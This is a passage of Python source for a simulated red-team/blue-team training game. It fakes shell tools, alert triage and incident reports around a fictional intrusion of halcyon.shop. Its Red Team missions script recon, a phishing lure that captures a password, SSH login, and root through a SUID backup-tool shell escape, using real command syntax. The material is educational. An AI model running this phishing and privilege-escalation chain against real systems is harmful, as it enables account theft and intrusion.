        return [f"mv: cannot stat '{files[0]}': No such file or directory"]
    def cmd_rm(self, a, stdin):
        for f in [x for x in a if not x.startswith("-")]:
            p = self.resolve(f)
            if "shell.php" in p: self.flags.add("webshell_removed")
            self.fs.files.pop(p, None)
        return []
    def cmd_whoami(self, a, stdin): return ["root" if self.is_root else self.user]
    def cmd_id(self, a, stdin):
        return ["uid=0(root) gid=0(root) groups=0(root)" if self.is_root else f"uid=1001({self.user}) gid=1001({self.user}) groups=1001({self.user})"]
    def cmd_uname(self, a, stdin): return ["Linux halcyon 5.15.0-91-generic x86_64 GNU/Linux"]
    def cmd_history(self, a, stdin): return [f"{i+1}  {h}" for i, h in enumerate(self.history)]
    def cmd_clear(self, a, stdin):
        print("\033c", end=""); return []
    def cmd_ps(self, a, stdin):
        lines = (getattr(self, "ps_override", None) or PS_OUTPUT).splitlines()
        if self.killed:
            miner_pid = getattr(self, "campaign_pid", 1337)
            out = []
            for l in lines:
                parts = l.split()
                if len(parts) >= 2 and parts[1].isdigit() and int(parts[1]) in self.killed:
                    continue
                if miner_pid in self.killed and ".beacon" in l:
                    continue
                out.append(l)
            lines = out
        return lines
    def cmd_ss(self, a, stdin):
        if "-6" in a:
            lines = (getattr(self, "ss6_override", None) or SS6_OUTPUT).splitlines()
            if "blocked_ip6" in self.flags: lines = [l for l in lines if "2001:db8:85a3" not in l]
            return lines
        lines = (getattr(self, "ss_override", None) or SS_OUTPUT).splitlines()
        if "blocked_ip" in self.flags:
            blocked = set(getattr(self, "blocked_ips", set())) | {"185.220.101.47"}
            lines = [l for l in lines if not any(b in l for b in blocked)]
        return lines
    def cmd_netstat(self, a, stdin): return self.cmd_ss(a, stdin)
    def cmd_dig(self, a, stdin):
        tgt = a[-1] if a else ""
        if "evil.example" in tgt: return [f"{tgt}.  60  IN  A  198.51.100.23"]
        if "AAAA" in a:
            if tgt == "halcyon.shop": return ["halcyon.shop.  300  IN  AAAA  2001:db8::5"]
            if "evil" in tgt or "halcyon-support" in tgt: return [f"{tgt}.  60  IN  AAAA  2001:db8:85a3::8a2e:370:7334"]
            return [f"{tgt}.  300  IN  AAAA  2001:db8::1"]
        info = NET.get(tgt)
        if not info: return [f";; Could not resolve {tgt} (try halcyon.shop or halcyon-support.net)"]
        self.flags.add(f"dig_{tgt}")
        return [f"; <<>> DiG 9.18 <<>> {tgt}", "", ";; ANSWER SECTION:", info["dig"]]
    def cmd_nslookup(self, a, stdin): return self.cmd_dig(a, stdin)
    def cmd_whois(self, a, stdin):
        tgt = a[-1] if a else ""
        info = NET.get(tgt)
        if not info: return [f"No match for {tgt}"]
        self.flags.add(f"whois_{tgt}")
        return info["whois"].splitlines()
    def cmd_nmap(self, a, stdin):
        tgt = a[-1] if a else ""
        if "-6" in a:
            self.flags.add("nmap6_halcyon.shop")
            return ["Starting Nmap 7.94", "", "Nmap scan report for halcyon.shop (2001:db8::5)", "Host is up.", "", "PORT    STATE SERVICE  VERSION", "22/tcp  open  ssh      OpenSSH 8.2p1 Ubuntu", "80/tcp  open  http     Apache httpd 2.4.49", "443/tcp open  https    Apache httpd 2.4.49", "", "This host is reachable over IPv6 too — your IPv4 scan missed this whole surface."]
        info = NET.get(tgt)
        if not info: return [f"Failed to resolve {tgt}."]
        self.flags.add(f"nmap_{tgt}")
        return ["Starting Nmap 7.94 ( https://nmap.org )", ""] + info["nmap"].splitlines()
    def cmd_curl(self, a, stdin):
        url = a[-1] if a else ""
        if "halcyon-support.net" in url:
            self.flags.add("curl_evil")
            return ["HTTP/1.1 200 OK", "Server: nginx/1.18", "Content-Type: text/html", "", "<html><title>Halcyon Billing — Sign In</title> (fake login page — steals passwords!)"]
        if "halcyon.shop" in url:
            return ["HTTP/1.1 200 OK", "Server: Apache/2.4.49", "Content-Type: text/html"]
        return [f"curl: (6) Could not resolve host: {url}"]
    def cmd_ping(self, a, stdin):
        tgt = a[-1] if a else ""
        ip = NET.get(tgt, {}).get("ip", tgt)
        return [f"PING {tgt} ({ip}) 56(84) bytes of data.", f"64 bytes from {ip}: icmp_seq=1 ttl=64 time=0.8 ms", "", f"--- {tgt} ping statistics ---", "1 packets transmitted, 1 received, 0% packet loss"]
    def cmd_sha256sum(self, a, stdin):
        files = [x for x in a if not x.startswith("-")]
        out = []
        for f in files:
            p = self.resolve(f)
            if self.fs.is_file(p):
                h = hashlib.sha256(self.fs.read(p).encode()).hexdigest()
                out.append(f"{h}  {f}")
            else: out.append(f"sha256sum: {f}: No such file or directory")
        return out or ["usage: sha256sum <file>"]
    def cmd_strings(self, a, stdin):
        files = [x for x in a if not x.startswith("-")]
        if not files: return ["usage: strings <file>"]
        p = self.resolve(files[0])
        if not self.fs.is_file(p): return [f"strings: {files[0]}: No such file or directory"]
        return [l for l in self.fs.read(p).splitlines() if len(l) >= 4]
    def cmd_ssh(self, a, stdin):
        if not a: return ["usage: ssh user@host"]
        tgt = a[0]
        if "halcyon.shop" in tgt and "sarah" in tgt:
            if "creds_found" not in self.flags and "phish_sent" not in self.flags:
                return ["Permission denied (publickey,password). — you don't have Sarah's password yet. Do the phishing mission first (R2)."]
            self.flags.add("ssh_in"); self.host = "halcyon"; self.user = "sarah"; self.cwd = "/home/sarah"; self.is_root = False
            return ["Welcome to Ubuntu 22.04 LTS", "Last login: Fri Nov 14 23:41:02 2026 from " + getattr(self, "campaign_ip", "185.220.101.47"), "", "sarah@halcyon — you are in. Now: sudo -l, then look for a way up."]
        return [f"ssh: connect to host {tgt} port 22: Connection refused / no such user"]
    def cmd_sudo(self, a, stdin):
        if not a: return ["usage: sudo <command>  |  sudo -l"]
        if a[0] == "-l":
            if self.host == "halcyon" and self.user == "sarah":
                return ["Matching Defaults entries for sarah on halcyon:", "    env_reset, mail_badpass", "", "User sarah may run the following commands on halcyon:", "    (root) NOPASSWD: /usr/local/bin/backup-tool"]
            return ["User " + self.user + " may not run sudo on this host."]
        if "backup-tool" in " ".join(a):
            return self.cmd_backup_tool(["--shell"] if "--shell" in a else [], stdin)
        return [f"sudo: {a[0]}: command not found"]
    def cmd_backup_tool(self, a, stdin):
        if "--shell" in a:
            if self.host != "halcyon":
                return ["backup-tool: not found here — you need to be on halcyon.shop (ssh in first)."]
            self.is_root = True; self.flags.add("got_root")
            return ["Backup tool running as root (SUID)...", "--shell flag: dropping to a root shell.", "# you are now root. Type 'whoami' to confirm, then plant your flag."]
        return ["Halcyon backup tool v1.2 — backup complete. (Tip: try --help... or --shell)"]
    def cmd_gophish(self, a, stdin):
        return self._send_phish(a)
    def cmd_send_phish(self, a, stdin):
        return self._send_phish(a)
    def _send_phish(self, a):
        txt = " ".join(a)
        if "sarah" not in txt:
            return ["gophish: pick a target — e.g.  gophish send --target sarah@halcyon.shop --template invoice"]
        self.flags.add("phish_sent")
        self.fs.put("/home/ghost/loot/creds.txt", "CAPTURED CREDENTIALS (phishing simulator — training only)\n\nsarah@halcyon.shop : Summer2026!\nSource: fake login page halcyon-support.net/invoice/4471\nSarah clicked the link and 'logged in'. The password is now yours.\n")
        self.flags.add("creds_found")
        return ["[+] Email sent to sarah@halcyon.shop (template: invoice)", "[+] Sarah clicked the link at 23:38 and entered her password.", "[+] Credentials captured — see /home/ghost/loot/creds.txt", "[!] Lesson: this is why training + MFA matter. One click = full access."]
    def cmd_iptables(self, a, stdin):
        txt = " ".join(a)
        import re as _re2
        _m = _re2.search(r"(\d+\.\d+\.\d+\.\d+)", txt)
        if _m and "DROP" in txt:
            self.flags.add("blocked_ip"); self.blocked_ips.add(_m.group(1))
            return [f"[+] Firewall rule added: DROP all traffic from {_m.group(1)}", "    Attacker IP blocked."]
        if "185.220.101.47" in txt and "DROP" in txt:
            self.flags.add("blocked_ip")
            return ["[+] Firewall rule added: DROP all traffic from 185.220.101.47", "    Attacker IP blocked."]
        return ["iptables: rule added (simulated). Use: iptables -A INPUT -s <IP> -j DROP"]
    def cmd_kill(self, a, stdin):
        if not a: return ["usage: kill <PID>"]
        try: pid = int(a[0])
        except ValueError: return ["kill: invalid PID"]
        camp_pid = getattr(self, "campaign_pid", None)
        if pid in (1337, 1338, 3041, 4041, 5041, 6041, 6042, 6043) or pid == getattr(self, "variant_pid", None) or (camp_pid is not None and pid == camp_pid):
            self.killed.add(pid); self.flags.add("killed_miner" if pid in (1337, camp_pid) else "killed_beacon")
            return [f"[+] Process {pid} killed."]
        return [f"kill: ({pid}) — No such process (check ps aux)"]
    def cmd_passwd(self, a, stdin):
        if "-l" in a:
            for u in a:
                if u not in ("-l", "passwd"): self.locked_users.add(u)
            self.flags.add("account_locked"); return [f"passwd: password expiry information changed. Account {' '.join([u for u in a if u != '-l'])} LOCKED."]
        return ["passwd: only -l <user> is simulated here. Try: passwd -l sarah"]
    def cmd_usermod(self, a, stdin):
        if "-L" in a and "sarah" in a:
            self.flags.add("account_locked"); return ["Account sarah locked."]
        return ["usermod: try: usermod -L sarah"]

    # -- v0.2: alerts, rules, MITRE -------------------------------------
    def cmd_alerts(self, a, stdin):
        if not self.alerts: return ["No alerts in the queue. (Try this in mission B4 or B7.)"]
        out = ["ALERT QUEUE — triage the CRITICAL/HIGH ones first:"]
        for aid, al in self.alerts.items():
            st = "triaged:" + al.get("verdict", "?") if al.get("triaged") else "OPEN"
            out.append(f"  {aid}  [{al['sev']}] {al['title']}  ({st})")
        out.append("Use: investigate <id>  then  triage <id> true-positive | false-positive")
        return out
    def cmd_investigate(self, a, stdin):
        if not a: return ["usage: investigate <alert-id>  — e.g. investigate AL-101"]
        al = self.alerts.get(a[0].upper())
        if not al: return [f"No alert {a[0]} — type 'alerts' to list them."]
        return [f"--- {a[0].upper()} [{al['sev']}] {al['title']} ---"] + al["evidence"].splitlines() + ["", "Now investigate with real commands (grep / ps / ss / dig), then: triage " + a[0].upper() + " true-positive | false-positive"]
    def cmd_triage(self, a, stdin):
        if len(a) < 2: return ["usage: triage <id> true-positive | false-positive"]
        aid, verdict = a[0].upper(), a[1].lower().replace("_", "-")
        al = self.alerts.get(aid)
        if not al: return [f"No alert {aid}."]
        if verdict not in ("true-positive", "false-positive"): return ["verdict must be true-positive or false-positive"]
        if not al.get("triaged"): self.triage_order.append(aid)
        al["triaged"] = True; al["verdict"] = verdict
        correct = (verdict == "true-positive") == al["real"]
        if correct:
            self.flags.add(f"triaged_{aid}")
            return [f"[+] {aid} triaged as {verdict} — correct."]
        self.flags.add(f"triaged_{aid}_wrong")
        return [f"[!] {aid} triaged as {verdict} — the debrief will explain why that was wrong. You can re-triage it."]
    def cmd_escalate(self, a, stdin):
        if not a: return ["usage: escalate <id>"]
        al = self.alerts.get(a[0].upper())
        if not al: return [f"No alert {a[0]}."]
        if not al.get("triaged"): return ["Triage it first: triage " + a[0].upper() + " true-positive | false-positive"]
        if al["real"]:
            self.flags.add(f"escalated_{a[0].upper()}")
            return [f"[+] {a[0].upper()} escalated to Incident Response. Good call — this one was real."]
        return [f"[!] {a[0].upper()} escalated, but it was a false positive — escalating noise wastes the IR team's time."]
    def cmd_close(self, a, stdin):
        if not a: return ["usage: close <id>"]
        al = self.alerts.get(a[0].upper())
        if not al: return [f"No alert {a[0]}."]
        if not al.get("triaged"): return ["Triage it first."]
        if not al["real"]:
            self.flags.add(f"closed_{a[0].upper()}")
            return [f"[+] {a[0].upper()} closed as a false positive. Correct — no incident here."]
        return [f"[!] {a[0].upper()} closed, but it was a REAL attack. Closing a real incident is the worst mistake in triage."]
    def cmd_rule(self, a, stdin):
        if not a: return ["usage: rule new <name> | rule test <name> | rule list"]
        if a[0] == "list":
            if not self.rules: return ["No rules yet. Try: rule new ioc-rule   and   rule new behaviour-rule"]
            return [f"  {n}: {r['kind']} — pattern: {r['pattern']}" for n, r in self.rules.items()]
        if a[0] == "new" and len(a) >= 2:
            name = a[1]
            kind = "ioc" if "ioc" in name else "behavioural" if "behav" in name else "ioc"
            pat = "185.220.101.47" if kind == "ioc" else "Failed password (20+ then Accepted) OR process in /tmp"
            self.rules[name] = {"kind": kind, "pattern": pat}
            self.flags.add(f"rule_{name}")
            return [f"[+] Rule '{name}' created ({kind}). Pattern: {pat}", "Test it: rule test " + name]
        if a[0] == "test" and len(a) >= 2:
            r = self.rules.get(a[1])
            if not r: return [f"No rule {a[1]} — rule list to see yours."]
            testlog = self.fs.read("/var/log/test-auth.log") or ""
            if r["kind"] == "ioc":
                hits = testlog.count("185.220.101.47")
                self.flags.add("rule_ioc_tested")
                return [f"Rule '{a[1]}' (IOC) tested against the FRESH log (new attacker, new IP):", f"  Hits: {hits}", "  The new attacker uses a different IP, so the IOC rule MISSED them.", "  Lesson: IOCs catch this attacker once. Behaviour catches the pattern."]
            hits = testlog.count("Failed password")
            self.flags.add("rule_behaviour_tested")
            return [f"Rule '{a[1]}' (behavioural) tested against the FRESH log:", f"  Failed logins seen: {hits}", "  Hits: 1 attack pattern (many failures, then a success) — FIRED, even with a new IP.", "  Lesson: behaviour survives an IP change."]
        return ["usage: rule new <name> | rule test <name> | rule list"]
    def cmd_mitre(self, a, stdin):
        return ["MITRE ATT&CK — tactics in the Halcyon attack:", "  Recon: T1595 Active Scanning, T1592 Gather Victim Host Information", "  Initial Access: T1566.001 Spearphishing Link, T1190 Exploit Public-Facing Application", "  Persistence/Execution: T1059 Command-Line Interface, T1496 Resource Hijacking (miner)", "  Privilege Escalation: T1068 Exploitation for Privilege Escalation, T1078 Valid Accounts", "  Command & Control: T1071 Application Layer Protocol", "Map an event: map <event> <technique>  e.g. map phishing T1566.001", "Events: recon, phishing, web-exploit, valid-accounts, privesc, miner, callback"]
    def cmd_map(self, a, stdin):
        correct = {"recon": "T1595", "phishing": "T1566.001", "web-exploit": "T1190", "valid-accounts": "T1078", "privesc": "T1068", "miner": "T1496", "callback": "T1071"}
        if len(a) < 2: return ["usage: map <event> <technique>  — e.g. map phishing T1566.001"]
        ev, tech = a[0].lower(), a[1].upper()
        if ev not in correct: return [f"Unknown event '{ev}'. Events: recon, phishing, web-exploit, valid-accounts, privesc, miner, callback"]
        if tech == correct[ev]:
            self.mitre_map[ev] = tech; self.flags.add(f"mapped_{ev}")
            return [f"[+] {ev} = {tech} — correct."]
        return [f"[!] {ev} is not {tech}. Check 'mitre' for the technique list and try again."]
    def cmd_timeline(self, a, stdin):
        tl = getattr(self, "campaign_timeline", None)
        if tl is not None:
            labels = {e["key"]: e["label"] for e in CAMPAIGN_EVENT_ORDER}
            if len(a) >= 2 and a[0].lower() == "order":
                try: seq = [tl[int(x) - 1] for x in a[1:]]
                except (ValueError, IndexError): return ["usage: timeline order <numbers> — e.g. timeline order 3 1 2 4 5 6 7"]
                if len(seq) != len(tl) or set(seq) != set(tl): return ["Use each number once — all 7 events, in attack order."]
                if seq == getattr(self, "campaign_timeline_order", []):
                    self.flags.add("timeline_ordered")
                    return ["[+] Timeline correct: recon → phish sent → clicked → login → privesc → miner → contained.", "    That chain is the story of the incident — it goes in the report."]
                right = sum(1 for x, y in zip(seq, self.campaign_timeline_order) if x == y)
                return [f"[!] Not quite — {right}/7 events are in the right place. Think: what had to happen FIRST for the next step to work?"]
            out = ["INCIDENT TIMELINE — the campaign's events, OUT OF ORDER. Put them in attack order:"]
            for i, key in enumerate(tl, 1): out.append(f"  {i}. {labels[key]}")
            out.append("Order them: timeline order <n> <n> <n> <n> <n> <n> <n>")
            return out
        if len(self.mitre_map) < 4: return [f"Map at least 4 events first (you have {len(self.mitre_map)}). Use: map <event> <technique>"]
        order = ["recon", "phishing", "web-exploit", "valid-accounts", "privesc", "miner", "callback"]
        out = ["ATTACK TIMELINE — Halcyon, 14 Nov 2026:"]
        for ev in order:
            if ev in self.mitre_map: out.append(f"  {ev}: {self.mitre_map[ev]}")
        self.flags.add("timeline_built")
        return out + ["", "That chain is the story of the whole incident, in a language every SOC understands."]

    # -- v0.4: live campaign, indicators, report ---------------------------
    def cmd_campaign(self, a, stdin):
        if a and a[0].lower() == "new":
            if "BLUE" in getattr(self, "side", ""):
                return ["campaign new is a Red Team action — Blue cannot rewrite the evidence it is investigating."]
            c = new_campaign()
            self.campaign = c; self.campaign_ip = c["attacker_ip"]; self.campaign_pid = c["miner_pid"]; self.campaign_port = c["callback_port"]
            return [f"[+] New campaign started. Fresh attacker IP: {c['attacker_ip']} (miner PID {c['miner_pid']}, callback port {c['callback_port']}).", "    Play R1–R3 again and this campaign's evidence will be what Blue finds."]
        c = getattr(self, "campaign", None) or get_campaign()
        if "BLUE" in getattr(self, "side", ""):
            return ["campaign is not available to Blue Team — seeing Red's notes would spoil the investigation.", "Investigate the logs instead: grep, ps, ss."]
        if c.get("canned"):
            return ["No live campaign yet — Blue would see the canned Halcyon attack (185.220.101.47).", "Play R1 to start a live campaign with a fresh attacker IP."]
        lines = [f"CAMPAIGN — attacker IP {c['attacker_ip']}, callback port {c['callback_port']}, miner PID {c['miner_pid']}",
                 f"Target: {c['target_user']}@halcyon.shop via {c['domain']} ({c['lure']} lure)", "Events so far:"]
        for ev in CAMPAIGN_EVENT_ORDER:
            mark = "[x]" if ev["key"] in c.get("events_done", []) else "[ ]"
            lines.append(f"  {mark} {ev['label']}")
        if c.get("extra"): lines.append("Extra: " + ", ".join(c["extra"]))
        return lines
    def cmd_indicators(self, a, stdin):
        c = getattr(self, "campaign", None)
        if not c: return ["No campaign loaded — play B14 after B3."]
        if len(a) < 5: return ["usage: indicators <attacker-IP> <phish-domain> <user> <miner-PID> <callback-port>", "e.g. indicators 45.148.10.77 halcyon-support.net sarah 1311 4444"]
        ip, dom, user, pid, port = a[0], a[1].lower(), a[2].lower(), a[3], a[4]
        want = [("IP", ip, c["attacker_ip"]), ("domain", dom, c["domain"]),
                ("user", user, c["target_user"]), ("PID", pid, str(c["miner_pid"])),
                ("port", port, str(c["callback_port"]))]
        wrong = [name for name, got, exp in want if got != exp]
        if not wrong:
            self.flags.add("indicators_named")
            return ["[+] All five indicators match the evidence. That is your IOC list — use it in the report."]
        return [f"[!] {len(wrong)} of 5 wrong: {', '.join(wrong)}. Check the evidence again — grep the logs, ps for the PID, ss for the port."]
    def cmd_report(self, a, stdin):
        c = getattr(self, "campaign", None)
        if not c: return ["No campaign loaded — play B14 after B3."]
        if "BLUE" not in getattr(self, "side", ""):
            return ["report is a Blue Team step — finish Red first, then investigate as Blue."]
        print("--- INCIDENT REPORT — answer each part (one line each) ---")
        try:
            what = input("1. What happened? ")
            tl = input("2. Timeline, first to last (what came first, what came last)? ")
            ind = input("3. Indicators (IP, domain, user, PID, port)? ")
            fix = input("4. What was contained, and what should change? ")
        except (EOFError, KeyboardInterrupt):
            return ["Report cancelled — nothing saved. Type 'report' to try again."]
        text = "\n".join([what, tl, ind, fix])
        low = text.lower()
        missing = []
        for need in [c["attacker_ip"], c["domain"], c["target_user"], str(c["miner_pid"]), str(c["callback_port"])]:
            if need.lower() not in low: missing.append(need)
        if "recon" not in low: missing.append("the first step (recon)")
        if "contain" not in low: missing.append("what was contained")
        if missing:
            return [f"[!] Report sent back — missing: {', '.join(missing)}. A real IR report must name the real indicators and cover the whole attack, start to finish.", "Type 'report' and try again."]
        report_text = ("INCIDENT REPORT — Halcyon intrusion, 14 Nov 2026\n"
                       f"What happened: {what}\nTimeline: {tl}\n"
                       f"Indicators: {ind}\nContainment and fixes: {fix}\n"
                       f"IOCs: {c['attacker_ip']} | {c['target_user']} | PID {c['miner_pid']} | port {c['callback_port']} | {c['domain']}\n")
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "incident-report.txt")
        try:
            with open(path, "w") as f: f.write(report_text)
        except Exception: pass
        self.fs.put("/home/analyst/incident-report.txt", report_text)
        self.flags.add("report_written")
        return ["[+] Report saved to incident-report.txt — graded and accepted.",
                f"    IOCs: {c['attacker_ip']} | {c['target_user']} | PID {c['miner_pid']} | port {c['callback_port']} | {c['domain']}"]

    # -- v0.3: IPv6, DNS, malware, hunt ----------------------------------
    def cmd_ip(self, a, stdin):
        if "-6" in a and "addr" in a:
            return ["1: lo: <LOOPBACK> mtu 65536", "    inet6 ::1/128 scope host", "2: eth0: <BROADCAST,MULTICAST,UP> mtu 1500", "    inet6 fe80::a00:27ff:fe4e:66a1/64 scope link", "    inet6 2001:db8::5/64 scope global", "    inet6 2001:db8::5/64 scope global dynamic", "", "This host is DUAL-STACK: it has IPv4 AND IPv6. An attacker on IPv6 will not appear in IPv4 logs."]
        if "addr" in a:
            return ["2: eth0: <BROADCAST,MULTICAST,UP> mtu 1500", "    inet 10.0.0.5/24 scope global eth0", "    inet6 fe80::a00:27ff:fe4e:66a1/64 scope link", "    inet6 2001:db8::5/64 scope global"]
        if "-6" in a and "route" in a:
            return ["2001:db8::/64 dev eth0 proto kernel", "fe80::/64 dev eth0 proto kernel", "default via fe80::1 dev eth0"]
        return ["usage: ip -6 addr | ip addr | ip -6 route"]
    def cmd_ping6(self, a, stdin):
        tgt = a[-1] if a else ""
        return [f"PING {tgt} 56 data bytes", f"64 bytes from {tgt}: icmp_seq=1 ttl=64 time=0.9 ms", "", f"--- {tgt} ping statistics ---", "1 packets transmitted, 1 received, 0% packet loss"]
    def cmd_ip6tables(self, a, stdin):
        txt = " ".join(a)
        import re as _re3
        m = _re3.search(r"([0-9a-fA-F:]+::[0-9a-fA-F:]+)", txt)
        if m and "DROP" in txt:
            self.flags.add("blocked_ip6"); self.blocked_ips.add(m.group(1))
            return [f"[+] ip6tables rule added: DROP all traffic from {m.group(1)}"]
        return ["ip6tables: rule added (simulated). Use: ip6tables -A INPUT -s <IPv6> -j DROP"]
    def cmd_file(self, a, stdin):
        if not a: return ["usage: file <filename>"]
        f = a[0]
        if f.endswith(".exe") or "invoice.pdf.exe" in f: return [f"{f}: ELF 64-bit LSB executable, x86-64 — NOT a PDF, despite the name."]
        if f.endswith(".pdf"): return [f"{f}: PDF document, version 1.7"]
        if f.endswith(".php"): return [f"{f}: PHP script, ASCII text"]
        if f.endswith(".tar.gz"): return [f"{f}: gzip compressed data"]
        return [f"{f}: ASCII text"]
    def cmd_hunt(self, a, stdin):
        if not a: return ["usage: hunt <your hypothesis>  — e.g. hunt someone is beaconing out slowly"]
        self.flags.add("hunt_started")
        return ["Hypothesis recorded: " + " ".join(a), "Now prove it or rule it out with the logs. A hunt with no evidence either way is not finished — show your work with grep / ps / ss."]
    def cmd_help(self, a, stdin):
        return ["Commands in this sim: ls cd pwd cat head tail grep sort uniq awk cut wc find",
                "  echo cp mv rm touch mkdir sha256sum strings ps ss netstat dig nslookup whois",
                "  nmap curl ping ssh sudo find iptables kill passwd usermod history clear",
                "  gophish send-phish backup-tool",
                "Game commands: help | hint (= full lesson on next step) | lesson <word> | objectives | explain <command> | quit",
                "  v0.2: alerts | investigate <id> | triage <id> <verdict> | escalate <id> | close <id> | rule new|test|list | mitre | map <event> <technique> | timeline",
                "  v0.3: ip -6 addr | ss -6 | ping6 <ipv6> | dig AAAA <domain> | nmap -6 <host> | ip6tables -A INPUT -s <ipv6> -j DROP | file <file> | hunt <hypothesis>",
                "  v0.4: campaign | campaign new | timeline order <n...> | indicators <ip> <domain> <user> <pid> <port> | report",
                "Pipes work:  grep Failed /var/log/auth.log | awk '{print $11}' | sort | uniq -c",
                "Redirection works:  echo hello > file.txt  |  cat file.txt"]
    def cmd_hint(self, a, stdin): return ["(hint is handled by the mission — type 'hint' on its own line)"]
    def cmd_objectives(self, a, stdin): return ["(objectives are shown by the mission — type 'objectives' on its own line)"]
    def cmd_explain(self, a, stdin):
        if not a: return ["usage: explain <command>  — e.g. explain grep"]
        return [EXPLAIN.get(a[0], f"No explainer for '{a[0]}' yet — try explain grep")]


# ------------------------------------------------------------------ missions
def _has(sh, *subs): return sh.has_cmd(*subs)
def _line_has(sh, *subs):
    # all parts in ONE typed line (so 'nmap' + '-sV' can't be faked across two commands)
    return any(all(s.lower() in line for s in subs) for line in sh.executed)
def _output_has(sh, cmd_subs, out_sub):
    # the command was run AND its output actually contained the evidence
    for line, out in getattr(sh, "cmd_log", []):
        if all(s.lower() in line for s in cmd_subs):
            if any(out_sub.lower() in o.lower() for o in out): return True
    return False
def _pipeline_has(sh, *subs):
    return any(all(s.lower() in line for s in subs) for line in sh.executed)
def _norm(s):
    import re as _re
    return _re.sub(r"\s+", " ", _re.sub(r"[^a-z0-9./]+", " ", s.lower())).strip()

MISSIONS = [
{
 "id": "R1", "side": "RED TEAM — GHOST", "title": "Recon",
 "user": "ghost", "host": "kali", "cwd": "/home/ghost",
 "brief": """MISSION R1 — RECON  (Red Team)
Halcyon Ltd hired you to test them before a real criminal does.
Scope: halcyon.shop ONLY. Nothing else. No denial-of-service.

Your job: find out what Halcyon is running from the outside.
Start with the notes in this folder — ls, then cat targets.txt.

Real tools, real syntax: whois, dig, nmap -sV
""",
 "objectives": [
   ("whois", "Run whois on halcyon.shop", lambda sh: _output_has(sh, ["whois", "halcyon.shop"], "Halcyon Ltd")),
   ("dig", "Run dig on halcyon.shop", lambda sh: _output_has(sh, ["dig", "halcyon.shop"], "10.0.0.5")),
   ("nmap", "Run nmap -sV on halcyon.shop and find the open ports", lambda sh: _line_has(sh, "nmap", "-sV", "halcyon.shop") and _output_has(sh, ["nmap", "halcyon.shop"], "Apache")),
 ],
 "hints": [
   "Start: ls, then cat targets.txt — it tells you the one target you may test.",
   "Try: whois halcyon.shop   then   dig halcyon.shop",
   "Try: nmap -sV halcyon.shop  — -sV detects service versions. Look for port 80 and the Apache version.",
 ],
 "quiz": [
   ("Which port serves the website? (just the number)", ["80"], "Port 80 is HTTP. 443 is HTTPS. 22 is SSH."),
   ("Which Apache version is Halcyon running?", ["2.4.49"], "Apache 2.4.49 — old, with known CVEs. That's your way in later."),
 ],
 "debrief": """DEBRIEF — R1
Recon is half of hacking. You never touched Halcyon — you just asked
public questions: whois (who owns it?), dig (what IP?), nmap (what's open?).
You found: SSH on 22, web on 80/443, Apache 2.4.49 (old).
A defender seeing this in logs would see a scan — and that IS detectable.
That's the whole game: Red leaves traces, Blue reads them.
+100 pts. Rank up: you can now read a scan like a SOC analyst.""",
},
{
 "id": "R2", "side": "RED TEAM — GHOST", "title": "The Phish",
 "user": "ghost", "host": "kali", "cwd": "/home/ghost",
 "brief": """MISSION R2 — THE PHISH  (Red Team)
Recon showed an old web server, but the fastest way in is usually a person.
OSINT first: who works at Halcyon, and what do they care about?

Check osint/ — cat the employee list and the company notes.
Then pick a lure and send it with the team's phishing simulator:
  gophish send --target sarah@halcyon.shop --template invoice
""",
 "objectives": [
   ("osint", "Read the OSINT: cat osint/employees.txt", lambda sh: _output_has(sh, ["employees.txt"], "Sarah Chen")),
   ("lure", "Read the lure: cat templates/invoice.txt", lambda sh: _output_has(sh, ["invoice.txt"], "halcyon-support.net")),
   ("send", "Send the phish to Sarah", lambda sh: "phish_sent" in sh.flags),
   ("creds", "Read the captured creds: cat loot/creds.txt", lambda sh: _output_has(sh, ["creds.txt"], "Summer2026")),
 ],
 "hints": [
   "ls osint/  then  cat osint/employees.txt — who handles invoices?",
   "cat templates/invoice.txt — that's the lure. Notice the link domain is NOT halcyon.shop.",
   "Send it: gophish send --target sarah@halcyon.shop --template invoice  — then cat loot/creds.txt",
 ],
 "quiz": [
   ("Why did Sarah click? One word: what was the email about?", ["invoice"], "An overdue invoice — urgency + something she deals with every day."),
   ("What one control would have stopped this even after the click?", ["mfa", "2fa", "two-factor", "two factor"], "MFA. A stolen password alone isn't enough if login needs a second factor."),
 ],
 "debrief": """DEBRIEF — R2
Phishing isn't magic, it's psychology: a believable sender, urgency,
and a job the person actually does. Sarah handles invoices, so an
'overdue invoice' from a look-alike domain worked.
The fake login page (halcyon-support.net) captured her password:
Summer2026! — and she reuses it. That's R3.
Defenders: this is why you check the SENDER domain, not just the logo.
+100 pts.""",
},
{
 "id": "R3", "side": "RED TEAM — GHOST", "title": "Get In",
 "user": "ghost", "host": "kali", "cwd": "/home/ghost",
 "brief": """MISSION R3 — GET IN  (Red Team)
You have Sarah's password from R2 (check loot/creds.txt if you need it).
Now: ssh in as Sarah, look around, and get to root.

Steps: ssh sarah@halcyon.shop
       sudo -l                         (what can Sarah run as root?)
       find / -perm -4000              (SUID files — run as their owner)
       /usr/local/bin/backup-tool --shell
       whoami  — then plant your flag:  echo pwned > /root/flag.txt
""",
 "objectives": [
   ("ssh", "SSH in as Sarah: ssh sarah@halcyon.shop", lambda sh: "ssh_in" in sh.flags),
   ("sudo", "Check sudo rights: sudo -l", lambda sh: _output_has(sh, ["sudo", "-l"], "backup-tool")),
   ("suid", "Find SUID files: find / -perm -4000", lambda sh: _line_has(sh, "find", "-4000") and _output_has(sh, ["find", "-4000"], "backup-tool")),
   ("root", "Get a root shell via backup-tool --shell", lambda sh: "got_root" in sh.flags),
   ("flag", "Plant the flag: echo pwned > /root/flag.txt", lambda sh: sh.fs.is_file("/root/flag.txt") and "pwned" in (sh.fs.read("/root/flag.txt") or "").lower()),
 ],
 "hints": [
   "First: cat loot/creds.txt for the password, then ssh sarah@halcyon.shop",
   "On Halcyon: sudo -l — Sarah can run ONE thing as root. What is it?",
   "find / -perm -4000 finds it, then run it with --shell. Then: echo pwned > /root/flag.txt",
 ],
 "quiz": [
   ("What does SUID mean — the file runs as who?", ["root", "owner"], "SUID = runs as the file's OWNER. This one is owned by root, so it runs as root."),
   ("What should Halcyon have done instead?", ["least privilege", "remove", "no shell", "mfa"], "Least privilege: Sarah shouldn't have sudo to a tool with a shell escape — and MFA would have stopped the login."),
 ],
 "debrief": """DEBRIEF — R3
Full chain: recon -> phish -> stolen password -> SSH -> sudo/SUID -> root.
One weak password + one misconfigured tool = the whole store.
That's why Blue Team cares about failed logins, sudo use, and weird
processes — you left all three in the logs. Now go be Blue Team and
find yourself.
+150 pts. Red Team campaign complete.""",
},
{
